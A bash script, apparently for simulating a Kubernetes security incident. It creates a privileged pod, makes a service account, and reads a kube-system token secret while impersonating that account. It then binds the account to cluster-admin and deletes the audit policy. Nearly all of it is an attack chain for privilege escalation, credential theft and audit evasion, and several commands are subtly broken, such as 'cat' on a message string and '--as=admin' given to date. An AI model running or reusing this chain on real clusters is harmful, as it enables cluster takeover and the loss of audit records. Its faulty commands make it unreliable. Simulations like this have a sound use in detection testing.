#!/bin/bash

cat "Start simulating incident"

cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: privileged-pod
spec:
  containers:
  - name: pwn
    image: alpine
    command: ["sleep", "3600"]
    securityContext:
      privileged: true
  restartPolicy: Never
EOF

kubectl wait --for=condition=Ready pod/privileged-pod --timeout=300s

kubectl exec -i privileged-pod -- date --as=admin

kubectl create ns secure-ops
kubectl config set-context --current --namespace=secure-ops

kubectl create sa monitoring
kubectl run attacker-pod --image=alpine --overrides='{ "spec": { "serviceAccountName": "monitoring" } }' --command -- sleep 3600

kubectl auth can-i get secrets --as=system:serviceaccount:secure-ops:monitoring

kubectl get secret -n kube-system $(kubectl get secrets -n kube-system | grep default-token | head -n1 | awk '{print $1}') --as=system:serviceaccount:secure-ops:monitoring

cat <<EOF | kubectl apply -f -
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: escalate-binding
subjects:
- kind: ServiceAccount
  name: monitoring
  namespace: secure-ops
roleRef:
  kind: ClusterRole
  name: cluster-admin
  apiGroup: rbac.authorization.k8s.io
EOF

kubectl delete -f /etc/kubernetes/audit-policy.yaml --as=admin
